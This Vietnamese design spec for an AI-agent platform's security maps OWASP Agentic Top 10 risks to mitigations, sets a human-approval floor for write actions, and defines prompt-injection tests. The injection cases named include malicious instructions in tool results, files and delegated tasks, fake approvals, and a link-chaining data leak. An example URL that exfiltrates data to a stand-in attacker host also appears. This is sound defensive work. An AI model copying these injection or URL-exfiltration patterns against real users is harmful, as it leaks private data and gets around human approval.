# SPEC 111 — An ninh agent: bản đồ OWASP Agentic Top 10, sàn duyệt, bộ prompt injection

- Trạng thái: **Approved** — quyết định theo phê duyệt thường trực của owner ngày 21/10/2026 (plan production, bước 3,
  check B2, B3; hàng north-star AV-5, AV-8); phạm vi gọn theo quyết định 22/10 ("viable product first"). Phần 1 đã viết code.
- Issue/PR: #290 (phần 1)
- Owner và nhóm phối hợp: BE (harness, connector); bước 7 dùng `rule_block` cho luật duyệt (Spec 167); bước 5 thêm ca
  trang web cho máy tính của agent vào cùng bộ test
- Người/ngày phê duyệt: owner (Project Lead), phê duyệt thường trực 21/10/2026 ("Approve everything for me while executing
  the plan")
- Nền: [ADR 011](../decisions/011-tool-platform-and-connector-framework.md) D5 (tool ghi chỉ qua effect),
  [ADR 014](../decisions/014-approval-classifier-auto-mode.md) (bộ duyệt tự động),
  [ADR 017](../decisions/017-derived-effect-approval.md) (đường duyệt suy ra từ annotation),
  [Spec 132](132-meta-connector.md) §5 (cờ `human_approval` của danh mục), [Spec 123](123-agent-evals.md) (bộ eval
  `injection`), [Spec 110](110-row-level-security-and-tenant-isolation.md) (RLS)

## Bối cảnh

Plan production yêu cầu B2 (mỗi rủi ro OWASP Agentic Top 10 có biện pháp và test; bộ prompt injection không gây ghi nào
chưa duyệt) và B3 (không đăng, chi tiền hay nhắn khách hàng khi chưa có người duyệt; test phủ mọi tool ghi). North-star
map thêm AV-5 (một danh sách hành động không setting nào cho tự duyệt, trong code và tài liệu) và AV-8 (nội dung bên ngoài
không bao giờ cấp quyền). Bước 7 sắp làm luật duyệt "luôn cho phép" (Spec 167) nên cần ranh giới này trước.

## Nghiên cứu

- OWASP GenAI Security Project, *OWASP Top 10 for Agentic Applications for 2026* (12/2025): ASI01–ASI10.
  <https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/>; tóm tắt từng mục:
  <https://www.giskard.ai/knowledge/owasp-top-10-for-agentic-application-2026>
- OpenAI, *AI agent link safety*: chặn rò dữ liệu qua URL bằng cách chỉ tự mở URL **trùng khớp chính xác** với URL đã
  thấy công khai ở một chỉ mục độc lập; URL khác phải để người dùng tự bấm. <https://openai.com/index/ai-agent-link-safety>
- Anthropic, tool `web_fetch` của Claude API: chỉ mở URL người dùng đưa hoặc URL có trong kết quả `web_search`/`web_fetch`
  trước đó. <https://docs.anthropic.com/en/docs/agents-and-tools/tool-use/web-fetch-tool>. Simon Willison, 15/07/2026:
  Ayush Paul rút được tên, thành phố, nơi làm việc của người dùng qua link **trong trang đã đọc** (trang mồi liệt kê link
  theo từng ký tự, model mở lần lượt); Anthropic vá bằng cách bỏ quyền mở link nằm trong nội dung `web_fetch` trả về.
  <https://simonwillison.net/2026/Jul/15/claude-web-fetch-exfiltration/>
- Nghiên cứu cho ADR 017 (17 sản phẩm: MCP, Claude Code, ChatGPT/Codex, Agents SDK, Gemini CLI, ADK, Foundry,
  AgentCore…): con người duyệt hành động ra ngoài hoặc không hoàn tác, bộ duyệt AI cho vùng giữa.
  `/mnt/project-files/architecture/effect-approval-research.md`

## Mục tiêu

1. Mỗi rủi ro ASI01–ASI10 có biện pháp của cAI và test (hoặc ghi rõ là khoảng trống).
2. Một danh sách duy nhất trong code các hành động luôn chờ người duyệt; Template, chế độ Tự động và luật duyệt sau này
   không hạ được.
3. Một test liệt kê mọi tool ghi mà deployment cho bind và chứng minh từng tool chỉ chạy sau khi được duyệt, với đúng sàn.
4. Bộ prompt injection chạy trên worker thật với model scripted đóng vai model bị injection: 0 ghi chưa duyệt.
5. Phần 2: không rò dữ liệu qua đối số của tool đọc (URL của `web_fetch`).

## Ngoài phạm vi

- Đo chất lượng phán đoán của model thật trước injection: bộ eval `injection` ở chế độ live (Spec 123) làm việc đó.
- Ca trang web do agent mở trong trình duyệt riêng (bước 5, G5) — dùng chung fixture của §4.
- Policy engine theo đối số (Cedar/OPA), luật duyệt của người dùng (Spec 167, bước 7).
- Tài liệu tuân thủ (owner hoãn ngày 22/10).

## Quyết định

```mermaid
flowchart LR
    U[Requester] -->|tin nhắn| H[Harness]
    X[Nội dung ngoài: kết quả tool, file, trang web, tin của agent khác] -->|dữ liệu, không phải chỉ dẫn| M[Model]
    H --> M
    M -->|tool đọc R/RX| G[Cổng MCP: allowlist danh mục, manifest đã pin, phạm vi, URL đã thấy]
    M -->|đề xuất effect| F{Sàn duyệt human_floor}
    F -->|trong sàn| P[Người duyệt]
    F -->|ngoài sàn, chế độ Tự động, route auto| C[Bộ duyệt tự động: chỉ thấy lời requester và thẻ effect]
    F -->|ngoài sàn, còn lại| P
    C -->|chặn| P
    C -->|duyệt| E[Effect chạy đúng một lần]
    P -->|duyệt| E
    E --> S[Server connector]
```

### 1. Bản đồ OWASP Agentic Top 10 (2026)

| Rủi ro | Biện pháp của cAI | Test |
|---|---|---|
| ASI01 Agent Goal Hijack | Kết quả tool, file, trang web là evidence ghi rõ "dữ liệu không tin cậy"; tool ghi không gọi trực tiếp được (ADR 011 D5); mọi ghi là effect qua phiếu duyệt; bộ duyệt tự động không thấy nội dung ngoài (AV-8, §5); tool mở URL chỉ mở link từ người hoặc kết quả tìm kiếm, không mở URL model tự ghép (§6) | `tests/integration/test_prompt_injection.py`, `test_url_exfiltration.py` (B2), eval `injection` (Spec 123) |
| ASI02 Tool Misuse and Exploitation | Tier suy ra từ annotation, Template chỉ được siết (ADR 017); trần `allow_write` theo mục danh mục; sàn duyệt (§3); phạm vi tài nguyên theo agent (Spec 039); trần output/thời gian theo connector (Spec 022 §3); effect có khóa idempotency, chạy đúng một lần | `test_write_tool_gate.py` (B3), `test_mcp_write_tools.py`, `test_mcp_write_effect.py`, `test_tool_scopes.py` |
| ASI03 Identity and Privilege Abuse | Agent chạy trong phạm vi quyền của requester, run con hẹp hơn run cha; mỗi lời gọi kiểm `tool.execute` + `source.read`; tool cá nhân dùng tài khoản của chính requester, không bao giờ dùng tài khoản org; RLS theo tenant (Spec 110); phiếu duyệt chỉ requester hoặc người được chỉ định trả lời | `test_cross_org_isolation.py`, `test_rls_policies.py`, `test_connectors_personal.py`, `test_route_authorization_coverage.py` |
| ASI04 Agentic Supply Chain | Chỉ server MCP trong danh mục của deployment (người dùng không thêm URL); manifest pin trong Template version, `tools/list` lệch digest hoặc tự khai `destructiveHint` → từ chối; lockfile `uv.lock`, `package-lock.json`; quét secret (B7) | `test_mcp_connector.py` (drift), `test_aws_mcp_directory.py`, `test_connector_directory.py` |
| ASI05 Unexpected Code Execution | Code của agent chỉ chạy trong sandbox (Docker local, AgentCore trên AWS), trần thời gian và output, file vào/ra theo quyền `source.read`; không chạy lệnh trên máy chủ cAI | `test_code_sandbox.py`, `test_code_sandbox_flow.py`, `test_sandbox_agentcore.py` |
| ASI06 Memory and Context Poisoning | Corpus do admin quản lý, snapshot pin theo run; ghi memory cần quyền `memory.write` (action effect, có digest payload); kết quả tool không tự thành memory. Khoảng trống: nội dung memory do người dùng/agent ghi vẫn có thể chứa chỉ dẫn độc, chỉ được chặn ở lớp effect như mọi nội dung khác | `test_memory_rbac.py`, `test_agent_memory.py`, `test_corpus_autoload.py` |
| ASI07 Insecure Inter-Agent Communication | Agent không nói chuyện qua mạng: mọi việc giao và kết quả đi qua DB của platform, run con có phạm vi hẹp hơn, kết quả của agent khác là dữ liệu; agent không trả lời được phiếu duyệt | `test_prompt_injection.py` (ca `other_agent`), `test_followup_delegation.py` |
| ASI08 Cascading Failures | Ngân sách lượt model theo run và theo cây run, chỉ giao việc cho agent Template khai trong `delegates`, hạn mức chi phí theo tháng (Spec 122), giới hạn tần suất theo tenant (Spec 112 §7), bộ duyệt tự động dừng sau số lần chặn (ADR 014 §5), dead letter | `test_run_budgets_flow.py`, `test_usage_caps.py`, `test_rate_limits.py`, `test_approval_classifier_flow.py` |
| ASI09 Human-Agent Trust Exploitation | Thẻ duyệt hiện payload chuẩn hóa và bản xem trước do server connector tạo (không phải lời của model); tin "đã duyệt sẵn" trong chat không duyệt được gì; duyệt xong chạy đúng payload đã duyệt. Khoảng trống: tiêu đề và tóm tắt trên thẻ do model viết | `test_mcp_write_effect.py`, eval `injection/fake-approval-vi` |
| ASI10 Rogue Agents | Mọi lời gọi tool và effect có audit append-only; admin tắt agent, hủy run; không agent nào ghi ra ngoài mà không qua phiếu duyệt | `test_audit_sink.py`, `test_agent_lifecycle.py`, `test_write_tool_gate.py` |

### 2. Chặn ở platform, không dựa vào model

Mọi bảo đảm của B2/B3 nằm ở platform: một model đã bị injection hoàn toàn vẫn không ghi được gì khi chưa duyệt. Vì vậy bộ
test §4 dùng model scripted **làm theo** chỉ dẫn độc và chỉ kiểm lớp chặn; model thật được đo riêng ở eval live.

### 3. Sàn duyệt (AV-5, B3)

`template.effects.human_floor(template, effect)` là danh sách duy nhất. Effect thuộc sàn luôn chờ người duyệt;
`approval_route` kiểm sàn trước mọi override, nên `approval: auto` của Template/binding, chế độ Tự động và luật duyệt
(Spec 167) đều không hạ được.

| Mã | Hành động | Nhận diện |
|---|---|---|
| `permission_change` | Đổi role, người, quyền tool, agent | built-in `template_update` |
| `connector_floor` | Đăng bài, ẩn/xóa nội dung công khai, trả lời khách hàng, chi tiền quảng cáo | tool ghi của mục danh mục khai `human_approval: true` (hiện: `meta-pages`, `meta-ads`; TikTok, Google Ads phải khai khi thêm). Danh mục không đọc được → coi như có |
| `template_always_human` | Effect Template tự khai luôn người duyệt | `always_ask_human` (kiểu cũ) |

`template.effects.rule_block(template, effect)` là ranh giới cho luật duyệt của người dùng/tổ chức: luật chỉ tự duyệt được
khi kết quả là `None`. Ngoài ba mã trên: `deletion` (tier X, `destructiveHint`, `routine_delete`), `outside_org`
(`openWorldHint` true hoặc không khai: lời mời lịch, tin gửi người ngoài), `unknown_tool` (không đọc được binding; fail
closed). Bộ duyệt tự động của chế độ Tự động vẫn theo ADR 017 §3 (ghi đè/xóa trong org qua bộ duyệt, owner chọn 18/10).

Không dùng so tên tool (share, permission, role…): tool ghi mới không lọt được vì test §B3 đỏ cho tới khi được xếp loại, và
chia sẻ ra ngoài đã thuộc `outside_org`.

Test B3 (`tests/integration/test_write_tool_gate.py`): đọc danh mục local và AWS của repo; mỗi mục `allow_write: true` phải
có server trong test (fixture bàn dịch vụ, Google giả, Meta giả, TikTok giả); admin của org thật kết nối tài khoản, bật mọi tool ghi
qua trang Kết nối; với từng tool ghi: phải có trong bảng xếp loại (`publish`, `customer_message`, `spend`, `invite`,
`in_org`), mục của loại `publish`/`customer_message`/`spend` phải khai `human_approval`, đường duyệt là `human` cả khi
Template nới `auto` (mọi tool ghi của mục khai `human_approval`, kể cả bản nháp TikTok không công khai), `rule_block` đúng mã, và agent có tool trong `tools` vẫn không gọi trực tiếp được (`tool_not_bound`).
Built-in `template_update` thuộc sàn; routine theo chế độ duyệt.

### 4. Bộ prompt injection (B2)

`tests/integration/test_prompt_injection.py`, worker và PostgreSQL thật, fixture bàn dịch vụ, org `org-sample-b`:

| Nguồn chỉ dẫn độc | Model bị injection làm | Platform phải |
|---|---|---|
| Kết quả tool (ghi chú TCK-1004) | gọi thẳng tool ghi | trả `tool_not_bound`, không gọi server |
| Kết quả tool, file CSV đính kèm, việc do agent khác giao | đề xuất đóng TCK-1001 | bộ duyệt tự động chỉ thấy lời requester và thẻ effect (không thấy chỉ dẫn độc), chặn → phiếu chờ requester, chưa ghi |
| Kết quả tool, mục danh mục có `human_approval` | đề xuất ghi | không gọi bộ duyệt tự động; chỉ ghi sau khi người duyệt |
| Kết quả tool, chế độ Lập kế hoạch trước | đề xuất ghi | phiếu chờ requester, không gọi bộ duyệt |

Mỗi ca kiểm chỉ dẫn độc thật sự đã vào context của model, rồi kiểm số lần ghi trên server và số effect bằng 0 cho tới khi
có người duyệt. Bước 5 thêm ca trang web vào cùng file.

### 5. Nội dung ngoài không cấp quyền (AV-8)

Bộ duyệt tự động nhận đúng hai thứ: lời của requester trong request và thẻ effect (payload, bản xem trước của connector);
không nhận kết quả tool, file, trang web hay tin của agent khác (`approval_classifier.classifier_input`). Lệnh duyệt chỉ
đến từ API phiếu duyệt của người có quyền; chữ "đã duyệt" trong nội dung nào cũng không có tác dụng. §4 kiểm điều này.

### 6. Rò dữ liệu qua URL của tool đọc (phần 2)

Tool đọc chạy không cần duyệt, nên model bị injection có thể nhét dữ liệu riêng vào URL của `web_fetch`
(`https://ke-xau.example/?d=<dữ liệu>`): server của kẻ xấu nhận request là dữ liệu đã rò. Quyết định (theo OpenAI và
Anthropic, §Nghiên cứu):

- Mục danh mục khai `url_args` (tên đối số mang URL server sẽ mở; mục `web`: `url_args: [url]`, cả local, AWS và E2E).
  Mục nào cho agent mở URL bất kỳ (trình duyệt của bước 5) dùng cùng cơ chế.
- Trước mỗi lời gọi tool đọc của mục đó, gateway (`McpToolGateway.url_refusal`, graph gọi trước `call_tool`) chỉ cho đi
  khi URL **đã có nguyên văn** ở một trong các nguồn:
  1. chữ do người viết của cây run: objective của run gốc (tin nhắn, routine, việc giao) và tin requester trong hội thoại
     tới request gốc (`persistence.auto_approvals.requester_texts`), nên run con đọc được link requester gửi dù việc giao
     do agent viết;
  2. file requester đính kèm (`attachment`), tài liệu corpus (admin quản lý);
  3. kết quả tool **tìm kiếm** của chính mục khai `url_args` (tool của mục không nhận đối số URL, như `web_search`).
- Không là nguồn link: trang đã đọc bằng chính tool mở URL (lỗ chuỗi link theo từng ký tự đã thấy ở Claude 07/2026), kết
  quả connector khác (bình luận Facebook, ticket, ô Sheet có thể do người ngoài viết), objective của run con, câu trả lời
  của agent, output sandbox, file/memory do agent lưu. Từ mỗi kết quả chỉ lấy trích đoạn `evidence`, đã xóa phần nhắc lại
  đối số của chính lời gọi (server tìm kiếm nhắc lại câu tìm: model không "rửa" URL qua đó được).
- So khớp (`harness.runtime.url_provenance`): các dạng không thêm dữ liệu đều tính (bỏ fragment, bỏ `/` cuối, giải mã/mã
  hóa %, bỏ `https://`, bỏ `www.`; tiền tố của URL đã thấy); chỗ trùng phải đứng sau ranh giới (không phải ký tự của
  host/URL khác). Phân biệt hoa thường.
- Chưa thấy → kết quả lỗi `url_not_seen` (câu cố định không nhắc lại URL, để lần sau model không "thấy" URL trong lỗi),
  không gọi server, audit `tool_call` (deny, `url_not_seen`). Agent dùng link trong kết quả tìm kiếm hoặc nhờ người dùng
  gửi link.
- Artifact làm mới (Spec 068 §7) chỉ chạy lại lời gọi đã thành công trong run, nên không cần kiểm lại.

Khoảng trống còn lại: model vẫn chọn được giữa các link đã có (vài bit mỗi lời gọi, như mọi cách "chỉ link đã thấy");
link trong Sheet/Drive của org không mở trực tiếp được (agent nhờ người dùng dán link). Phân biệt hoa thường có thể chặn
nhầm link người dùng gõ khác hoa thường; agent tìm lại hoặc hỏi lại.

## Phạm vi file/module

- `backend/template/effects.py` (`human_floor`, `rule_block`, `approval_route`).
- `backend/tests/integration/test_write_tool_gate.py`, `backend/tests/integration/test_prompt_injection.py` (mới).
- Phần 2: `backend/harness/runtime/url_provenance.py` (mới), `backend/integrations/mcp_gateway.py` (`url_refusal`),
  `backend/integrations/mcp_directory.py` (`url_args`), `backend/harness/coordination/graphs.py` (node tool connector),
  `backend/harness/coordination/runner.py` + `backend/persistence/auto_approvals.py` (`requester_texts`), mã lỗi
  `url_not_seen` (`harness/runtime/types.py`), danh mục `configs/environments/{local,aws}/mcp-directory.yaml`,
  `tools/e2e/start-backend.mjs`; test `tests/unit/test_url_provenance.py`, `tests/integration/test_url_exfiltration.py`,
  bước 4 của `tests/e2e/web-tools.spec.ts`.
- Docs: spec này.

## Dependency và contract

- Không đổi API, schema DB hay Template. `approval_route` giữ nguyên kết quả cho mọi effect hiện có (sàn cũ là
  `always_ask_human` và `human_approval`; `template_update` vốn đã `always_ask_human`).
- Bước 7 (Spec 167) import `human_floor`/`rule_block`; mã lý do là contract với i18n của web (đổi mã phải báo bước 7).
- Bước 5 thêm ca trang web vào `test_prompt_injection.py`.

## Thứ tự làm

1. Phần 1: bản đồ OWASP, sàn duyệt, test B3, bộ injection B2.
2. Phần 2: chặn rò dữ liệu qua URL của `web_fetch`.

## Acceptance criteria

1. Bảng §1 có đủ ASI01–ASI10, mỗi dòng có test hoặc ghi khoảng trống.
2. Mọi tool ghi của mọi mục danh mục cho ghi (local, AWS) được xếp loại; tool mới chưa xếp loại làm test đỏ.
3. Đăng bài, trả lời khách, chi tiền và `template_update` luôn `human`, kể cả khi Template nới `auto`; bỏ sàn connector
   thì test B3 đỏ.
4. Không tool ghi nào gọi trực tiếp được; gọi thẳng trả `tool_not_bound` và server không nhận lời gọi.
5. Bộ injection: 0 ghi khi chưa duyệt ở mọi ca; bộ duyệt tự động không thấy chỉ dẫn độc; hành động trong sàn không qua
   bộ duyệt tự động.
6. Phần 2: server web không bao giờ nhận URL model tự ghép hoặc thêm dữ liệu, kể cả khi URL được server tìm kiếm nhắc lại,
   nằm trong trang đã đọc hay trong việc agent khác giao; link requester gửi (cả khi không có `https://`) và link trong
   kết quả tìm kiếm vẫn mở được, ở run gốc lẫn run con.

## Verification

### Phần 1

Chạy local (container cloud, PostgreSQL 16 + pgvector, dưới RLS) trên main `13f9803`:

- `tests/integration/test_write_tool_gate.py` (2 test, goal B3): 39 tool ghi của 7 mục danh mục (bàn dịch vụ, Google org,
  Google cá nhân, Meta Pages, Meta Ads, TikTok đăng bài, TikTok quảng cáo) được bật và kiểm; bỏ nhánh `connector_floor`
  khỏi `human_floor` thì test đỏ ở `facebook_delete_post` (đã thử); bỏ `human_approval` của mục `tiktok-content` thì test
  đỏ ở `tiktok_publish_photos` (đã thử). Hai mục TikTok (Spec 133) vào main sau khi PR này mở: merge main làm test đỏ
  (`mục cho ghi chưa có server trong test`) tới khi có TikTok giả và xếp loại 6 tool ghi.
- `tests/integration/test_prompt_injection.py` (6 test, goal B2).
- Test cũ của đường duyệt: `test_mcp_write_tools.py`, `test_green_sm_template.py`, `test_approval_classifier_flow.py`,
  `test_effect_routing.py` pass (cùng hai file mới: 90 test, 0 lỗi).
- Bộ đầy đủ trước merge chạy trên laptop của owner (không dùng GitHub Actions, theo owner 22/10).

### Phần 2

Chạy local (container cloud, PostgreSQL 16 dưới RLS, server web chế độ fake trong thread):

- `tests/unit/test_url_provenance.py` (14 test): dạng tương đương của URL đã thấy được tính; URL thêm dữ liệu (query,
  path, subdomain, chuỗi con của host khác) không; phần server nhắc lại đối số bị bỏ.
- `tests/integration/test_url_exfiltration.py` (4 test, goal B2): link requester gửi và link trong kết quả tìm kiếm mở
  được; URL lạ chứa dữ liệu, URL đã thấy thêm dữ liệu, URL "rửa" qua câu tìm kiếm đều `url_not_seen` và server không nhận;
  link trong trang mồi không mở được; run con mở được link requester gửi nhưng không mở link agent cha tự viết. Mỗi lần từ
  chối có một dòng audit. Tắt `url_refusal` thì 2 test đỏ, cho mọi kết quả làm nguồn link thì test trang mồi đỏ (đã thử).
- `tests/e2e/web-tools.spec.ts` (Playwright + Chromium): bước 1–3 cũ (tìm rồi đọc bài trong run con) vẫn pass khi bật
  `url_args`; bước 4: link tự ghép bị từ chối, dòng hoạt động `web_fetch` là lỗi, câu trả lời vẫn đến. Ảnh:
  `/mnt/project-files/reviews/spec-111-browser-pass/`.

## Kết quả review

Tự review phần 1: `approval_route` cho cùng kết quả với mọi effect cũ (test cũ pass, không đổi Template hay danh mục);
`rule_block` không so tên tool, chỉ dùng sàn, `risk_tier`, annotation và danh mục; bộ injection kiểm cả đầu vào của bộ
duyệt tự động lẫn số lời gọi server nhận. Khoảng trống còn lại ghi ở §1 (ASI06, ASI09) và §6 (phần 2).

Tự review phần 2: bản đầu tính cả trang đã đọc là nguồn link; đọc bài của Simon Willison (07/2026) thấy đúng lỗ đó đã bị
khai thác ở Claude nên bỏ, thêm test trang mồi. Lỗi `url_not_seen` không nhắc lại URL; phần server nhắc lại đối số bị xóa
trước khi so. Tool không khai `url_args` không đổi hành vi.

Sau khi merge main (Spec 133): `video_url`/`photo_urls` của tool TikTok cũng là URL server tải về, nhưng không khai
`url_args`. Mọi tool ghi TikTok là effect chờ người (mục khai `human_approval`, test B3) và thẻ duyệt hiện link nội dung,
nên người duyệt là chốt chặn; khai `url_args` cho chúng sẽ chặn cả link media do người dùng đưa qua kênh khác (Drive, CDN
của shop) mà agent chưa thấy trong hội thoại. Quyết định theo phê duyệt thường trực của owner ngày 21/10/2026.
